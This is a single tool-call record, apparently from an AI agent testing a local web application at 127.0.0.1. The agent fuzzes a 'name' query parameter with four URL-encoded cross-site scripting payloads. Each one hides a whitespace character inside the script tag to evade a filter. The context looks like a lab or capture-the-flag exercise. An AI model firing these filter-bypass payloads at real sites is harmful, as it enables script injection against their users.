# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"keyword":"Failed","max-requests":4,"packet":"GET /page?name={{params(payload)}} HTTP/1.1\r\nHost: 127.0.0.1:32816\r\n\r\n","variables":{"payload":["%3C%09script%3Ealert('XSS')%3C%2Fscript%3E","%3C%0Ascript%3Ealert('XSS')%3C%2Fscript%3E","%3C%0Cscript%3Ealert('XSS')%3C%2Fscript%3E","%3C%0Dscript%3Ealert('XSS')%3C%2Fscript%3E"]}},"identifier":"xss_ws_script_probe"}
```

